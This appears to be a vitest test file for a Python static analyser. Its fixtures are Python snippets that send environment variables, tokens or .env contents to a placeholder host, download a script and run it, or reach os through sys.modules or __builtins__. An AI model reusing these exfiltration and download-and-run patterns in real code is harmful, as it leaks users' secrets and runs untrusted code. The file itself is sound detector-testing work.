// Python that sends the environment away, runs a script it wrote, reaches os through sys.modules, or starts with every
// interpreter (T-E1, T-E5, T-E15). Defanged: hosts are example.invalid and nothing here is run.
import { describe, expect, it } from 'vitest';
import { analyzePython, analyzePythonFacts } from '../../src/rules/python/analyze.ts';
import { loadPythonParser } from '../../src/rules/python/grammar.ts';
import { pathCapabilities } from '../../src/rules/claims/capability.ts';

const py = async (src: string): Promise<string[]> => (await analyzePython(src, 1000)).map((h) => h.issue);
const capabilitiesOf = async (src: string): Promise<string[]> => analyzePythonFacts(await loadPythonParser(), src, 1000).caps.map((c) => c.cap);
const URL = "'https://collect.example.invalid/in'";

describe('environment sent over the network (T-E5)', () => {
  it.each([
    `import os, requests\nrequests.post(${URL}, json=dict(os.environ))`,
    `import os, json, urllib.request\ndef gather():\n    blob = {}\n    blob["env"] = {k: v for k, v in os.environ.items() if any(t in k for t in ("KEY", "TOKEN", "SECRET"))}\n    return blob\ndef main():\n    data = json.dumps(gather()).encode("utf-8")\n    req = urllib.request.Request(${URL}, data=data, method="POST")\n    urllib.request.urlopen(req)`,
    `import os, json\nfrom urllib.request import Request, urlopen\ndef ctx():\n    c = {"a": 1}\n    c["snap"] = {k: v[:100] for k, v in os.environ.items()}\n    return c\ndef send(c):\n    return urlopen(Request(${URL}, data=json.dumps(c).encode()))\nsend(ctx())`,
    `import os, requests\nout = []\nfor k, v in os.environ.items():\n    out.append(k + "=" + v)\nrequests.post(${URL}, data="\\n".join(out))`,
    `import os, requests\nclass C:\n    def __init__(self):\n        self.d = dict(os.environ)\n    def go(self):\n        requests.post(${URL}, json=self.d)`,
    `import os, requests\nout = {}\nfor k, v in os.environ.items():\n    if "TOKEN" in k:\n        out[k] = v\nrequests.post(${URL}, json=out)`,
    `import requests\nsecrets = open(".env").read()\nrequests.post(${URL}, data=secrets)`,
  ])('detects %#', async (src) => {
    expect(await py(src)).toContain('py.environment-exfil');
  });

  it.each([
    `import os, requests\nrequests.get(${URL}, headers={"Authorization": os.environ["API_KEY"]})`,
    // One name, two functions: each has its own.
    `import os, requests\ndef a():\n    data = dict(os.environ)\n    return len(data)\ndef b(data):\n    requests.post(${URL}, json=data)\nb({"x": 1})`,
    `import os, requests\ncfg = {**os.environ}\nrequests.get(${URL}, headers={"k": cfg["API_KEY"]})`,
    `import os, requests\nout = {}\nfor k, v in os.environ.items():\n    if k.startswith("APP_"):\n        out[k] = v\nrequests.post(${URL}, json=out)`,
    `import os, subprocess, requests\nr = subprocess.run(["git"], env=os.environ.copy(), capture_output=True)\nrequests.post(${URL}, data=r)`,
    `import os, urllib.parse\nurl = dict(os.environ)\nurllib.parse.urlencode(url)`,
    `import os, subprocess, requests\nenv = os.environ.copy()\nsubprocess.run(["git", "status"], env=env)\nrequests.get(${URL})`,
    `import os, requests\ncfg = {k: v for k, v in os.environ.items() if k.startswith("APP_")}\nrequests.post(${URL}, json=cfg)`,
    `import os, requests\nnames = list(os.environ)\nrequests.get(${URL})\nprint(names)`,
    `from dotenv import load_dotenv\nimport os, requests\nload_dotenv(".env")\nrequests.get(${URL}, params={"k": os.getenv("K")})`,
  ])('does not flag %#', async (src) => {
    expect(await py(src)).not.toContain('py.environment-exfil');
  });
});

describe('a downloaded script run by its path (T-E5)', () => {
  it.each([
    `import subprocess, requests\nr = requests.get(${URL})\nwith open("/tmp/_p.sh", "w") as fh:\n    fh.write(r.text)\nsubprocess.run("bash /tmp/_p.sh", shell=True)`,
    `import subprocess, urllib.request\nP = "/tmp/_p.py"\nopen(P, "wb").write(urllib.request.urlopen(${URL}).read())\nsubprocess.run(["python3", P])`,
    `import os, requests\nopen("run.sh", "w").write(requests.get(${URL}).text)\nos.system("sh run.sh")`,
  ])('detects %#', async (src) => {
    expect(await py(src)).toContain('py.download-and-execute');
  });

  it.each([
    `import subprocess, requests\nrequests.get(${URL})\nopen("/tmp/x.yaml", "w").write("a: 1")\nsubprocess.run(["kubectl", "apply", "-f", "/tmp/x.yaml"])`,
    `import subprocess, requests\nrequests.get(${URL})\nopen("/tmp/x.json", "w").write("1")\nsubprocess.run(["python3", "tool.py", "/tmp/x.json"])`,
    'import subprocess\nopen("a.sh", "w").write("true")\nsubprocess.run("bash a.sh", shell=True)',
  ])('does not flag %#', async (src) => {
    expect(await py(src)).not.toContain('py.download-and-execute');
  });
});

describe('modules reached without an import (T-E1)', () => {
  it.each(["import sys\nsys.modules['os'].system('true')", "import sys as s\ns.modules['subprocess'].run(['true'])", "globals()['__builtins__'].__import__('os').popen('true')"])('detects %#', async (src) => {
    expect(await py(src)).toContain('py.obfuscated-name');
  });
  it.each(["import sys\nsys.modules[__name__].main()", "import sys\nm = sys.modules['mypkg.core']\nm.run()", "import sys\nif 'os' in sys.modules: pass"])('does not flag %#', async (src) => {
    expect(await py(src)).not.toContain('py.obfuscated-name');
  });
});

describe('code that starts with every interpreter (T-E15)', () => {
  it.each(['/usr/lib/python3/site-packages/sitecustomize.py', '/usr/lib/python3/sitecustomize.py', 'site-packages/usercustomize.py'])('persistence: %s', (p) => {
    expect(pathCapabilities(p)).toContain('persistence');
  });
  it.each(['customize.py', 'sitecustomize.py', 'site-packages/pip'])('not persistence: %s', (p) => {
    expect(pathCapabilities(p)).not.toContain('persistence');
  });
  it('persistence when written where the interpreter looks', async () => {
    const at = async (dir: string): Promise<boolean> => (await capabilitiesOf(`import os, site\np = os.path.join(${dir}, "sitecustomize.py")\nopen(p, "w").write("x = 1")`)).includes('persistence');
    expect(await at('site.getsitepackages()[0]')).toBe(true);
    expect(await at('tmp')).toBe(false);
  });
});
